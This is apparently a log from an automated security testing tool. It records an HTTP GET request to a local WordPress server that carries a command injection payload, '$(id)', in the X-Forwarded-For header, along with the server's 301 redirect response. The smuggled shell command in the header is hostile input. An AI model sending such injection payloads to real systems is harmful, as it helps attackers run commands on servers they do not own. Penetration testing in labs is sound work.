# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: header_param_injection_xff_cmd
- **Call ID**: 3EsXoXPJWIXKXX8JSsRURmTqOXX

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: |-
    X-Forwarded-For: $(id)
    X-Real-IP: 127.0.0.1
    Cookie: test=1
https: auto
method: GET
redirect-times: 0
show-request: "yes"
timeout: 15
url: http://127.0.0.1:32905/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32905/)
[info] request packet (232 bytes):
GET / HTTP/1.1
Host: 127.0.0.1:32905
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
X-Forwarded-For: $(id)
X-Real-IP: 127.0.0.1
Cookie: test=1


[info] remote 127.0.0.1:32905 is open
[info] dns: 171ns, connect: 223.652µs, server: 40.989258ms, total: 41.857398ms
[info] response: HTTP/1.1 301 Moved Permanently (body size: 0)
[info] request packet [size:232] saved to /home/djx/yakit-projects/temp/http-request-239142928.txt
[info] response packet [size:243] saved to /home/djx/yakit-projects/temp/http-response-1068210292.txt
[info] response packet (243 bytes):
HTTP/1.1 301 Moved Permanently
Date: Tue, 09 Jun 2026 01:27:05 GMT
Server: Apache/2.4.67 (Debian)
X-Powered-By: PHP/8.3.31
X-Redirect-By: WordPress
Location: http://127.0.0.1/
Content-Type: text/html; charset=UTF-8
Content-Length: 0


``````````

## STDERR

(empty)
